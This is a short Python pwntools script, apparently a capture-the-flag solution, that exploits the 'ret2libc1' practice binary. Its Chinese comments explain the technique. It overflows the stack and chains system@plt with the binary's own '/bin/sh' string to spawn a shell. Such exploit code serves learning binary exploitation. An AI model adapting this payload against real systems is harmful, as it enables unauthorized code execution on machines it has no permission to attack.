#!/usr/bin/env python3
"""ret2libc1 —— 复用一个已经存在于 PLT 的 system，参数用程序里的 "/bin/sh"。

程序和 ret2text 的差别：system 的调用点在 secure() 里只被 scanf 的随机数分支
保护，没法直接跳；但 system@plt 和 "/bin/sh" 都在，于是自己拼栈帧：
    [system@plt][返回地址占位]["/bin/sh"]
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from pwn import log, p32

from common import load, launch, need, prove

BIN = "challenges/ret2libc1/ret2libc1"
RET_OFFSET = 0x6C + 4


def main() -> int:
    elf = load(BIN)
    system_plt = elf.plt["system"]
    binsh = next(elf.search(b"/bin/sh\x00"), None)
    need("system@plt", system_plt, 0x08048460)
    need("/bin/sh", binsh, 0x08048720)
    log.info("system@plt = %#x, \"/bin/sh\" = %#x", system_plt, binsh)

    payload = b"A" * RET_OFFSET + p32(system_plt) + p32(0xDEADBEEF) + p32(binsh)
    log.info("栈帧：[system@plt][0xdeadbeef][/bin/sh]")

    sh = launch(BIN)
    sh.recvuntil(b"RET2LIBC >_<")
    sh.sendline(payload)
    return 0 if prove(sh) else 1


if __name__ == "__main__":
    raise SystemExit(main())
